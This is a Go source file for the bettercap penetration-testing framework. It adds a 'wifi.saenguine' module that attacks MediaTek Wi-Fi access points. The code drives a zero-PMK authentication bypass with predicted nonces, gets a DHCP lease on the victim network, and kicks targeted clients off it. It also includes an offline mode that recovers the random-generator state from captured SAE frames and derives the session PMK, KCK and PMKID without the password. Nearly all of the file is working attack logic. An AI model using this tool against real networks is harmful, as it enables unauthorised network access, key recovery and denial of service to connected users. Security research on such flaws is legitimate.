//go:build linux

package wifi

import (
	"context"
	"encoding/binary"
	"encoding/hex"
	"errors"
	"fmt"
	"math/big"
	"net"
	"os"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/bettercap/bettercap/v2/modules/wifi/wpa"
	"github.com/bettercap/bettercap/v2/session"
)

func (mod *WiFiModule) registerSaenguineHandlers() {
	mod.AddParam(session.NewStringParameter("wifi.saenguine.primer", "auto", "^(auto|sae|mixed|wpa2)$",
		"Association primer to use for the zero-PMK chain: auto detects the target AKM, or force sae, mixed or wpa2."))
	mod.AddParam(session.NewStringParameter("wifi.saenguine.arp", "", "",
		"Optional 'sender_ip target_ip' pair for the encrypted ARP confirmation probe. Leave empty to auto-confirm with an encrypted DHCP discover and lease."))
	mod.AddParam(session.NewBoolParameter("wifi.saenguine.dhcp", "true",
		"If true, obtain a DHCP lease over the zero-key session and keep the offered address."))
	mod.AddParam(session.NewBoolParameter("wifi.saenguine.ping", "true",
		"If true, verify the zero-key session with encrypted ICMP echo requests."))
	mod.AddParam(session.NewIntParameter("wifi.saenguine.hold", "0",
		"Seconds to keep the zero-key session online after the lease, answering the router's ARP/ICMP probes (0 disables)."))
	mod.AddParam(session.NewStringParameter("wifi.saenguine.victim", "", "",
		"Optional MAC address of a connected client to remove through a protected 4-address frame once the zero-key session is up."))
	mod.AddParam(session.NewBoolParameter("wifi.saenguine.silent", "false",
		"If true, only log saenguine progress at debug level."))
	mod.AddParam(session.NewIntParameter("wifi.saenguine.clock_timeout", "15",
		"Seconds to wait for an ordinary handshake message 1 to calibrate the AP clock."))
	mod.AddParam(session.NewIntParameter("wifi.saenguine.clock_window", "60",
		"Initial clock search radius in seconds around the beacon TSF estimate."))
	mod.AddParam(session.NewIntParameter("wifi.saenguine.retries", "4",
		"Maximum association attempts for the zero-PMK handshake chain."))
	mod.AddParam(session.NewIntParameter("wifi.saenguine.burst", "128",
		"ANonce candidates sent per nonce phase."))
	mod.AddParam(session.NewIntParameter("wifi.saenguine.probe_repeats", "2",
		"Encrypted confirmation probes sent per candidate."))
	mod.AddParam(session.NewStringParameter("wifi.saenguine.boot_to_bss", "16.824", "",
		"Seconds from AP boot to BSS start, used only as the coarse clock fallback when no ordinary M1 can be calibrated."))
	mod.AddParam(session.NewBoolParameter("wifi.saenguine.clock_join", "false",
		"If true, actively associate as a WPA2-PSK station to obtain a clock M1 even when an ordinary client M1 might be available."))
	mod.AddParam(session.NewBoolParameter("wifi.saenguine.shadow", "true",
		"If true, create an IBSS shadow interface so the hardware acknowledges association responses and handshake frames; disable to use plain monitor injection."))
	mod.AddParam(session.NewStringParameter("wifi.saenguine.dhcp_hostname", "bettercap-saenguine", "",
		"Host name sent in DHCP option 12 on the zero-key session."))

	mod.AddHandler(session.NewModuleHandler("wifi.saenguine MODE|TARGET",
		`^wifi\.saenguine(?:\s+(.*))?$`,
		"SAEnguine MediaTek Wi-Fi attack suite. 'wifi.saenguine <ESSID|BSSID>' runs the full zero-PMK WPS-element authentication bypass chain (clock recovery, residue-leaving association, WPS association, predicted GenRandom nonce handshake, encrypted confirmation, optional DHCP/ping/client removal/hold). Additional modes: 'state <pcap> [bssid]' for offline SAE LFSR state search and PMK recovery; 'wps <target>'; 'preauth <target> <sender_ip> <target_ip>'; 'stale <target> <client_mac>'; 'kick <target> <victim_mac> [alg]'; 'kick4 <target> <victim_mac>'; 'pmf <target> <victim_mac>'; 'stop'.",
		func(args []string) error {
			cmd := ""
			if len(args) > 0 {
				cmd = args[0]
			}
			return mod.handleSaenguineCommand(cmd)
		}))
}

func splitFirstToken(s string) (string, string) {
	s = strings.TrimSpace(s)
	idx := strings.IndexAny(s, " \t")
	if idx < 0 {
		return s, ""
	}
	return s[:idx], strings.TrimSpace(s[idx+1:])
}

func parseIPv4(s string) ([]byte, error) {
	ip := net.ParseIP(strings.TrimSpace(s))
	if ip == nil {
		return nil, fmt.Errorf("invalid IPv4 address %q", s)
	}
	v4 := ip.To4()
	if v4 == nil {
		return nil, fmt.Errorf("%q is not an IPv4 address", s)
	}
	return append([]byte(nil), v4...), nil
}

func (mod *WiFiModule) loadSaenguineOptions() (*saenguineOptions, error) {
	opts := defaultSaenguineOptions()
	if err, v := mod.StringParam("wifi.saenguine.primer"); err == nil {
		opts.primer = v
	}
	if err, v := mod.StringParam("wifi.saenguine.arp"); err == nil && strings.TrimSpace(v) != "" {
		fields := strings.Fields(v)
		if len(fields) != 2 {
			return nil, errors.New("wifi.saenguine.arp must be 'sender_ip target_ip'")
		}
		sender, err := parseIPv4(fields[0])
		if err != nil {
			return nil, err
		}
		target, err := parseIPv4(fields[1])
		if err != nil {
			return nil, err
		}
		opts.useARP = true
		opts.arpSender = sender
		opts.arpTarget = target
	}
	if err, v := mod.BoolParam("wifi.saenguine.dhcp"); err == nil {
		opts.dhcp = v
	}
	if err, v := mod.BoolParam("wifi.saenguine.ping"); err == nil {
		opts.ping = v
	}
	if err, v := mod.IntParam("wifi.saenguine.hold"); err == nil {
		opts.hold = v
	}
	if err, v := mod.StringParam("wifi.saenguine.victim"); err == nil && strings.TrimSpace(v) != "" {
		victim, err := net.ParseMAC(strings.TrimSpace(v))
		if err != nil {
			return nil, fmt.Errorf("invalid wifi.saenguine.victim: %v", err)
		}
		opts.victim = victim
	}
	if err, v := mod.BoolParam("wifi.saenguine.silent"); err == nil {
		opts.silent = v
	}
	if err, v := mod.IntParam("wifi.saenguine.clock_timeout"); err == nil {
		opts.clockTimeout = time.Duration(v) * time.Second
	}
	if err, v := mod.IntParam("wifi.saenguine.clock_window"); err == nil {
		opts.clockWindow = v * wpa.MTKHZ()
	}
	if err, v := mod.IntParam("wifi.saenguine.retries"); err == nil {
		opts.retries = v
	}
	if err, v := mod.IntParam("wifi.saenguine.burst"); err == nil {
		opts.burst = v
	}
	if err, v := mod.IntParam("wifi.saenguine.probe_repeats"); err == nil {
		opts.probeRepeats = v
	}
	if err, v := mod.StringParam("wifi.saenguine.boot_to_bss"); err == nil && strings.TrimSpace(v) != "" {
		f, err := strconv.ParseFloat(strings.TrimSpace(v), 64)
		if err != nil {
			return nil, fmt.Errorf("invalid wifi.saenguine.boot_to_bss: %v", err)
		}
		opts.bootToBSS = f
	}
	if err, v := mod.BoolParam("wifi.saenguine.clock_join"); err == nil {
		opts.clockJoin = v
	}
	if err, v := mod.StringParam("wifi.saenguine.dhcp_hostname"); err == nil {
		opts.dhcpHostname = v
	}
	if opts.retries < 1 {
		opts.retries = 1
	}
	if opts.burst < 1 {
		opts.burst = 1
	}
	if opts.probeRepeats < 1 {
		opts.probeRepeats = 1
	}
	if opts.clockWindow < 0 {
		opts.clockWindow = 0
	}
	opts.maxCandidates = opts.retries * 5 * opts.burst
	return opts, nil
}

func (mod *WiFiModule) launchSaenguine(fn func(context.Context) error) error {
	mod.saenguineMu.Lock()
	if mod.saenguineCancel != nil {
		mod.saenguineMu.Unlock()
		return errors.New("saenguine attack already running")
	}
	mod.saenguineMu.Unlock()
	if mod.Running() {
		return errors.New("turn off wifi.recon first")
	}
	if mod.bruteforce.running.Load() {
		return errors.New("stop wifi.bruteforce first")
	}
	ctx, cancel := context.WithCancel(context.Background())
	mod.saenguineMu.Lock()
	mod.saenguineCancel = cancel
	mod.saenguineMu.Unlock()
	mod.writes.Add(1)
	go func() {
		defer mod.writes.Done()
		defer func() {
			cancel()
			mod.saenguineMu.Lock()
			mod.saenguineCancel = nil
			mod.saenguineMu.Unlock()
			_ = mod.SetRunning(false, nil)
		}()
		if err := fn(ctx); err != nil && !errors.Is(err, context.Canceled) {
			mod.Error("saenguine: %v", err)
		}
	}()
	return nil
}

func (mod *WiFiModule) handleSaenguineCommand(cmd string) error {
	cmd = strings.TrimSpace(cmd)
	if cmd == "" {
		return errors.New("usage: wifi.saenguine <ESSID|BSSID> | state <pcap> [bssid] | wps <target> | preauth <target> <sender_ip> <target_ip> | stale <target> <client_mac> | kick <target> <victim_mac> [alg] | kick4 <target> <victim_mac> | pmf <target> <victim_mac> | stop")
	}
	if cmd == "stop" {
		mod.stopSaenguine()
		return nil
	}
	first, rest := splitFirstToken(cmd)
	if first == "state" {
		return mod.runSaenguineState(strings.Fields(rest))
	}
	opts, err := mod.loadSaenguineOptions()
	if err != nil {
		return err
	}
	switch first {
	case "bypass":
		if rest == "" {
			return errors.New("usage: wifi.saenguine bypass <ESSID|BSSID>")
		}
		target, err := mod.resolveSaenguineTarget(rest)
		if err != nil {
			return err
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguineBypass(ctx, target, opts)
		})
	case "wps":
		if rest == "" {
			return errors.New("usage: wifi.saenguine wps <target>")
		}
		target, err := mod.resolveSaenguineTarget(rest)
		if err != nil {
			return err
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguineWPS(ctx, target, opts)
		})
	case "preauth":
		fields := strings.Fields(rest)
		if len(fields) != 3 {
			return errors.New("usage: wifi.saenguine preauth <target> <sender_ip> <target_ip>")
		}
		target, err := mod.resolveSaenguineTarget(fields[0])
		if err != nil {
			return err
		}
		senderIP, err := parseIPv4(fields[1])
		if err != nil {
			return err
		}
		targetIP, err := parseIPv4(fields[2])
		if err != nil {
			return err
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguinePreauth(ctx, target, senderIP, targetIP, opts)
		})
	case "stale":
		fields := strings.Fields(rest)
		if len(fields) != 2 {
			return errors.New("usage: wifi.saenguine stale <target> <client_mac>")
		}
		target, err := mod.resolveSaenguineTarget(fields[0])
		if err != nil {
			return err
		}
		victim, err := net.ParseMAC(fields[1])
		if err != nil {
			return fmt.Errorf("invalid client MAC %q: %v", fields[1], err)
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguineStale(ctx, target, victim, opts)
		})
	case "kick":
		fields := strings.Fields(rest)
		if len(fields) < 2 || len(fields) > 3 {
			return errors.New("usage: wifi.saenguine kick <target> <victim_mac> [alg 0|1]")
		}
		target, err := mod.resolveSaenguineTarget(fields[0])
		if err != nil {
			return err
		}
		victim, err := net.ParseMAC(fields[1])
		if err != nil {
			return fmt.Errorf("invalid victim MAC %q: %v", fields[1], err)
		}
		alg := 1
		if len(fields) == 3 {
			alg, err = strconv.Atoi(fields[2])
			if err != nil || (alg != 0 && alg != 1) {
				return errors.New("alg must be 0 or 1")
			}
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguineKick(ctx, target, victim, alg, opts)
		})
	case "kick4":
		fields := strings.Fields(rest)
		if len(fields) != 2 {
			return errors.New("usage: wifi.saenguine kick4 <target> <victim_mac>")
		}
		target, err := mod.resolveSaenguineTarget(fields[0])
		if err != nil {
			return err
		}
		victim, err := net.ParseMAC(fields[1])
		if err != nil {
			return fmt.Errorf("invalid victim MAC %q: %v", fields[1], err)
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguineKick4(ctx, target, victim, opts)
		})
	case "pmf":
		fields := strings.Fields(rest)
		if len(fields) != 2 {
			return errors.New("usage: wifi.saenguine pmf <target> <victim_mac>")
		}
		target, err := mod.resolveSaenguineTarget(fields[0])
		if err != nil {
			return err
		}
		victim, err := net.ParseMAC(fields[1])
		if err != nil {
			return fmt.Errorf("invalid victim MAC %q: %v", fields[1], err)
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguinePMF(ctx, target, victim, opts)
		})
	default:
		target, err := mod.resolveSaenguineTarget(cmd)
		if err != nil {
			return err
		}
		return mod.launchSaenguine(func(ctx context.Context) error {
			return mod.runSaenguineBypass(ctx, target, opts)
		})
	}
}

type saenguineCaptureFrame struct {
	link int
	data []byte
}

func readSaenguineCapture(path string) ([]saenguineCaptureFrame, error) {
	d, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	if len(d) < 4 {
		return nil, errors.New("capture file is too short")
	}
	magic := d[:4]
	classic := magic[0] == 0xd4 || magic[0] == 0xa1 || magic[0] == 0x4d
	if classic {
		var e binary.ByteOrder
		if magic[0] == 0xd4 || magic[0] == 0x4d {
			e = binary.LittleEndian
		} else {
			e = binary.BigEndian
		}
		if len(d) < 24 {
			return nil, errors.New("truncated pcap header")
		}
		link := int(e.Uint32(d[20:24]))
		out := make([]saenguineCaptureFrame, 0, 1024)
		off := 24
		for off+16 <= len(d) {
			incl := int(e.Uint32(d[off+8 : off+12]))
			if incl < 0 || off+16+incl > len(d) {
				break
			}
			out = append(out, saenguineCaptureFrame{link: link, data: append([]byte(nil), d[off+16:off+16+incl]...)})
			off += 16 + incl
		}
		return out, nil
	}
	if magic[0] == 0x0a && magic[1] == 0x0d && magic[2] == 0x0d && magic[3] == 0x0a {
		var e binary.ByteOrder = binary.LittleEndian
		if len(d) >= 12 && d[8] == 0x4d && d[9] == 0x3c && d[10] == 0x2b && d[11] == 0x1a {
			e = binary.LittleEndian
		} else {
			e = binary.BigEndian
		}
		links := make([]int, 0)
		out := make([]saenguineCaptureFrame, 0, 1024)
		off := 0
		for off+12 <= len(d) {
			btype := e.Uint32(d[off : off+4])
			blen := int(e.Uint32(d[off+4 : off+8]))
			if blen < 12 || off+blen > len(d) {
				break
			}
			if btype == 1 && off+10 <= len(d) {
				links = append(links, int(e.Uint16(d[off+8:off+10])))
			} else if btype == 6 && off+28 <= len(d) {
				ifid := int(e.Uint32(d[off+8 : off+12]))
				capLen := int(e.Uint32(d[off+20 : off+24]))
				if capLen < 0 || off+28+capLen > len(d) {
					capLen = blen - 28
				}
				if capLen < 0 {
					capLen = 0
				}
				link := -1
				if ifid >= 0 && ifid < len(links) {
					link = links[ifid]
				}
				out = append(out, saenguineCaptureFrame{link: link, data: append([]byte(nil), d[off+28:off+28+capLen]...)})
			}
			off += blen
		}
		return out, nil
	}
	return nil, errors.New("not a pcap or pcapng file")
}

func (mod *WiFiModule) runSaenguineState(args []string) error {
	if len(args) < 1 || len(args) > 2 {
		return errors.New("usage: wifi.saenguine state <pcap> [bssid]")
	}
	path := args[0]
	frames, err := readSaenguineCapture(path)
	if err != nil {
		return err
	}
	var bssid []byte
	if len(args) == 2 {
		mac, err := net.ParseMAC(args[1])
		if err != nil {
			return fmt.Errorf("invalid BSSID %q: %v", args[1], err)
		}
		bssid = append([]byte(nil), mac...)
	}
	extract := func(f saenguineCaptureFrame) ([]byte, bool) {
		if f.link == 127 {
			frame, err := wpa.MTKStripRadiotap(f.data)
			if err != nil {
				return nil, false
			}
			return frame, true
		}
		if f.link == 105 {
			return f.data, true
		}
		return nil, false
	}
	if bssid == nil {
		candidates := make(map[string][]byte)
		for _, f := range frames {
			frame, ok := extract(f)
			if !ok || len(frame) < 30 || frame[0] != 0xb0 || frame[1]&0x40 != 0 {
				continue
			}
			if binary.LittleEndian.Uint16(frame[24:26]) != 3 || binary.LittleEndian.Uint16(frame[26:28]) != 1 {
				continue
			}
			status := binary.LittleEndian.Uint16(frame[28:30])
			if status != 0 && status != 126 {
				continue
			}
			a2 := frame[10:16]
			a3 := frame[16:22]
			if !bytesEqual(a2, a3) {
				continue
			}
			candidates[net.HardwareAddr(a2).String()] = append([]byte(nil), a2...)
		}
		if len(candidates) == 0 {
			return errors.New("no AP SAE commit found in capture")
		}
		if len(candidates) > 1 {
			names := make([]string, 0, len(candidates))
			for name := range candidates {
				names = append(names, name)
			}
			return fmt.Errorf("AP commits from several BSSIDs (%s), select one with the second argument", strings.Join(names, ", "))
		}
		for _, mac := range candidates {
			bssid = mac
		}
	}
	capture := &wpa.MTKSAECapture{}
	for i, f := range frames {
		frame, ok := extract(f)
		if !ok {
			continue
		}
		capture.AddFrame(frame, bssid, i+1)
	}
	commits := capture.UniqueAPCommits()
	if len(commits) == 0 {
		return fmt.Errorf("no AP SAE commit from %s in capture", net.HardwareAddr(bssid))
	}
	selected := commits[len(commits)-1]
	scalar, err := wpa.MTKCommitScalar(selected.Body)
	if err != nil {
		return err
	}
	mod.Info("saenguine[state]: capture %s, AP %s -> client %s, packet %d, status %d", path, net.HardwareAddr(bssid), net.HardwareAddr(selected.STA), selected.Packet, selected.Status)
	mod.Info("saenguine[state]: AP commit scalar %064x", scalar)
	mod.Info("saenguine[state]: searching 2^32 candidate states ...")

	start := time.Now()
	var lastPercent int
	var progressMu sync.Mutex
	states := wpa.MTKSearchState(scalar, 0, uint64(1)<<32, false, func(tested uint64) {
		percent := int(tested * 100 / (uint64(1) << 32))
		progressMu.Lock()
		if percent >= lastPercent+10 {
			lastPercent = percent
			elapsed := time.Since(start).Seconds()
			rate := float64(0)
			if elapsed > 0 {
				rate = float64(tested) / elapsed / 1e6
			}
			mod.Info("saenguine[state]: %3d%%  %.0f Mstates/s  ETA %.1f s", percent, rate, func() float64 {
				if rate > 0 {
					return (float64(uint64(1)<<32-tested) / (rate * 1e6))
				}
				return 0
			}())
		}
		progressMu.Unlock()
	})
	elapsed := time.Since(start).Seconds()
	if len(states) == 0 {
		return fmt.Errorf("AP is not vulnerable to SAEnguine attack: no register state matches this scalar (%.1f s)", elapsed)
	}
	mod.Info("saenguine[state]: %d matching state(s) in %.1f s", len(states), elapsed)
	for _, state := range states {
		stream, _ := wpa.MTKStreamFrom(state, 64)
		randInt := new(big.Int).SetBytes(stream[:32])
		maskInt := new(big.Int).SetBytes(stream[32:64])
		mod.Info("saenguine[state]: state %#010x", state)
		mod.Info("saenguine[state]: rand %064x", randInt)
		mod.Info("saenguine[state]: mask %064x", maskInt)
		if len(capture.STACommits) == 0 {
			mod.Info("saenguine[state]: state found; PMK check skipped because capture has no station SAE commit")
			continue
		}
		res, err := wpa.MTKDerivePMKFromCapture(state, capture)
		if err != nil {
			mod.Warning("saenguine[state]: could not derive PMK: %v", err)
			continue
		}
		mod.Info("saenguine[state]: (rand + mask) mod r equals captured scalar: %v", res.ScalarMatch)
		mod.Info("saenguine[state]: PMK %s", hex.EncodeToString(res.PMK))
		mod.Info("saenguine[state]: KCK %s", hex.EncodeToString(res.KCK))
		mod.Info("saenguine[state]: PMKID %s", hex.EncodeToString(res.PMKID))
		if res.ConfirmChecked {
			if res.ConfirmMatch {
				mod.Info("saenguine[state]: RESULT: AP is vulnerable to SAEnguine attack - the session PMK was derived without the password (confirm verified from %s)", res.ConfirmSource)
			} else {
				mod.Warning("saenguine[state]: RESULT: AP is not vulnerable to SAEnguine attack; the state matches the scalar but the derived PMK did not reproduce a confirm value")
			}
		} else {
			mod.Info("saenguine[state]: state found; PMK check skipped because capture has no confirm frame")
		}
	}
	return nil
}

func bytesEqual(a, b []byte) bool {
	if len(a) != len(b) {
		return false
	}
	for i := range a {
		if a[i] != b[i] {
			return false
		}
	}
	return true
}
